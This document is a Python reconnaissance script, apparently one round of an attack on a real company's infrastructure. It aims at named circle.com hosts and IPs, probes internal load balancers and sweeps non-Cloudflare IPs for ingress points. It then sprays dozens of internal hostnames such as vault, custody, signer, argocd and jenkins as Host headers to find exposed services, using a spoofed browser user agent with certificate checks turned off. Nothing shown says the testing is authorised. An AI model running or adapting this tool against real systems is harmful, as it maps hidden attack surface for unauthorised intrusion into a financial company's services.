#!/usr/bin/env python3
# Round2: TCP-level reachability diagnostics for internal ELBs + control sweep of all non-CF IPs, spray any new ingress.
import socket, ssl, sys, tempfile, os, json, time, threading, queue

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

INTERNAL_ELB = [
    ("100.63.224.129", "radius.circle.com"),
    ("184.197.205.218", "radius-staging.circle.com"),
    ("184.196.83.65", "superset.circle.com"),
    ("98.85.246.68", "datahub.circle.com"),
    ("52.86.184.222", "superset-dev.data-platform.circle.com"),
    ("100.59.67.39", "datahub-dev.data-platform.circle.com"),
    ("54.236.139.29", "pi-eks-platform.shared.circle.com"),
    ("184.196.29.186", "pi-eks-platform.shared.circle.com"),
    ("54.173.20.166", "pi-eks-platform.shared.circle.com"),
    ("54.156.230.189", "pi-eks-platform.shared.circle.com"),
    ("3.208.96.230", "stg-pi-eks-platform.shared.circle.com"),
    ("52.203.170.34", "stg-pi-eks-platform.shared.circle.com"),
    ("184.193.242.187", "stg-pi-eks-platform.shared.circle.com"),
    ("52.22.31.121", "stg-pi-eks-platform.shared.circle.com"),
]

SPRAY_HOSTS = [
    "sonarqube.circle.com", "microvm.circle.com", "chatai.circle.com", "argocd.circle.com",
    "grafana.circle.com", "prometheus.circle.com", "retool.circle.com", "lens.circle.com",
    "custody.circle.com", "vault.circle.com", "kibana.circle.com", "jenkins.circle.com",
    "harbor.circle.com", "superset.circle.com", "trino.circle.com", "airflow.circle.com",
    "radius.circle.com", "verifier.circle.com", "pi-eks-platform.shared.circle.com",
    "pi.circle.com", "api.circle.com", "console.circle.com", "portal.circle.com",
    "ledger.circle.com", "signer.circle.com", "attester.circle.com",
    "settlement.circle.com", "tokenizer.circle.com", "consumer.circle.com",
    "wallet.circle.com", "signing.circle.com", "arc.circle.com",
    "ops.circle.com", "ops-stg.circle.com",
    "argocd.circle.internal", "sonarqube.circle.internal", "grafana.circle.internal",
    "vault.circle.internal", "superset.circle.internal", "chatai.circle.internal",
]


def tcp_probe(ip, port, tmo=5.0):
    t0 = time.time()
    s = socket.socket()
    s.settimeout(tmo)
    try:
        s.connect((ip, port))
        el = int((time.time() - t0) * 1000)
        s.close()
        return True, el, ""
    except Exception as e:
        return False, int((time.time() - t0) * 1000), type(e).__name__ + ":" + str(e)[:50]


def cert_names(der):
    try:
        pem = ssl.DER_cert_to_PEM_cert(der)
        fn = tempfile.mktemp()
        open(fn, "w").write(pem)
        d = ssl._ssl._test_decode_cert(fn)
        os.unlink(fn)
        cn = None
        for t in d.get("subject", ()):
            for k, v in t:
                if k == "commonName":
                    cn = v
        san = [v for k2, v in d.get("subjectAltName", ())][:3]
        return cn or "", "|".join(san)
    except Exception as e:
        return "", str(e)[:30]


def http_get(ip, sni, path="/", host=None, tmo=5.0, nb=300, port=443, tls=True):
    r = {"ip": ip, "sni": sni, "path": path, "st": None, "sz": 0, "sv": "", "ct": "",
         "loc": "", "cn": "", "san": "", "err": "", "body": "", "ms": 0}
    t0 = time.time()
    try:
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = socket.create_connection((ip, port), tmo)
            s.settimeout(tmo)
            ss = ctx.wrap_socket(s, server_hostname=sni)
            try:
                d = ss.getpeercert(binary_form=True)
                r["cn"], r["san"] = cert_names(d)
            except Exception:
                pass
            sock = ss
        else:
            sock = socket.create_connection((ip, port), tmo)
            sock.settimeout(tmo)
        req = "GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\nConnection: close\r\n\r\n" % (path, host or sni, UA)
        sock.sendall(req.encode())
        data = b""
        while len(data) < 100000:
            try:
                ch = sock.recv(65536)
            except socket.timeout:
                break
            if not ch:
                break
            data += ch
        sock.close()
        if not data:
            r["err"] = "EMPTY_REPLY"
        else:
            head, _, body = data.partition(b"\r\n\r\n")
            lines = head.decode("latin1", "replace").split("\r\n")
            if lines[0].startswith("HTTP/"):
                p = lines[0].split()
                r["st"] = int(p[1]) if len(p) > 1 and p[1].isdigit() else None
            hd = {}
            for ln in lines[1:]:
                if ":" in ln:
                    k, v = ln.split(":", 1)
                    hd[k.strip().lower()] = v.strip()
            if hd.get("transfer-encoding", "").lower() == "chunked":
                b = body
                try:
                    out = b""; i = 0
                    while True:
                        j = b.find(b"\r\n", i)
                        if j < 0: break
                        n = int(b[i:j].split(b";")[0], 16)
                        if n == 0: break
                        out += b[j + 2:j + 2 + n]; i = j + 4 + n
                    body = out
                except Exception:
                    pass
            r["sz"] = len(body)
            r["sv"] = hd.get("server", "")[:40]
            r["ct"] = hd.get("content-type", "")[:40]
            r["loc"] = hd.get("location", "")[:110]
            r["body"] = body[:nb].decode("utf8", "replace").replace("\n", " ").replace("\r", " ")
    except Exception as e:
        r["err"] = (type(e).__name__ + ":" + str(e))[:70]
    r["ms"] = int((time.time() - t0) * 1000)
    return r


def pf(tag, r):
    print("%s|%s|%s|%s|st=%s|sz=%s|sv=%s|ct=%s|loc=%s|cn=%s|err=%s|ms=%s|%s" % (
        tag, r["ip"], r["sni"], r["path"], r["st"], r["sz"], r["sv"], r["ct"], r["loc"], r["cn"],
        r["err"], r["ms"], r["body"][:200]), flush=True)


def main():
    ips = [l.strip() for l in open('base_ips.txt') if l.strip()]
    ip2h = {}
    for l in open('ip2host.txt'):
        p = l.split()
        if len(p) == 2:
            ip2h.setdefault(p[0], p[1])

    print("### P0 tcp diagnostics", flush=True)
    for ip, h in INTERNAL_ELB:
        for port in (443, 80):
            ok, el, err = tcp_probe(ip, port)
            print("TCP|%s|%s|port=%s|ok=%s|ms=%s|%s" % (ip, h, port, ok, el, err), flush=True)
        # quick TLS only if connect ok
    print("### P0b tls/http on 443 where tcp ok", flush=True)
    for ip, h in INTERNAL_ELB:
        r = http_get(ip, h, tmo=4.0)
        pf("T4", r)

    print("### P1 control sweep %d ips" % len(ips), flush=True)
    q = queue.Queue()
    for ip in ips:
        q.put(ip)
    out = []
    lock = threading.Lock()

    def w():
        while True:
            try:
                ip = q.get_nowait()
            except Exception:
                return
            h = ip2h.get(ip, ip)
            r = http_get(ip, h, tmo=4.0)
            with lock:
                out.append((ip, h, r))
                pf("P1", r)
            q.task_done()

    ths = [threading.Thread(target=w) for _ in range(8)]
    [t.start() for t in ths]
    [t.join() for t in ths]

    # classify ingress candidates
    ing = []
    for ip, h, r in out:
        if r["st"] is None:
            continue
        if r["sz"] == 21 and "default backend" in r["body"]:
            ing.append((ip, h, "nginx-default-backend"))
        elif r["cn"].endswith("circle.com") and r["sz"] > 0:
            ing.append((ip, h, "circle-cert"))
        elif r["st"] in (301, 302, 307, 308) and r["loc"]:
            ing.append((ip, h, "redirect"))
    print("### P2 ingress candidates " + json.dumps(ing[:20]), flush=True)

    uniq = []
    for ip, h, why in ing:
        if ip not in [u[0] for u in uniq]:
            uniq.append((ip, h))
    uniq = uniq[:6]
    print("### P3 spray targets " + json.dumps(uniq), flush=True)
    hits = []
    for ip, base in uniq:
        for h in SPRAY_HOSTS:
            r = http_get(ip, h, tmo=4.0)
            mark = ""
            if r["st"] is not None and r["sz"] > 60 and "default backend" not in r["body"]:
                mark = "**HIT**"
                hits.append((ip, h, r))
            print("S|%s|%s|st=%s|sz=%s|sv=%s|loc=%s|cn=%s|err=%s|%s|%s" % (
                ip, h, r["st"], r["sz"], r["sv"], r["loc"], r["cn"], r["err"], mark, r["body"][:160]), flush=True)
    print("### P4 extra paths on hits %d" % len(hits), flush=True)
    n = 0
    for ip, h, _ in hits:
        for p in ["/healthz", "/version", "/api/v1/", "/actuator/health"]:
            if n >= 40:
                break
            pf("P4|" + h, http_get(ip, h, path=p, tmo=5.0))
            n += 1
    print("DONE hits=%d" % len(hits), flush=True)


if __name__ == "__main__":
    main()
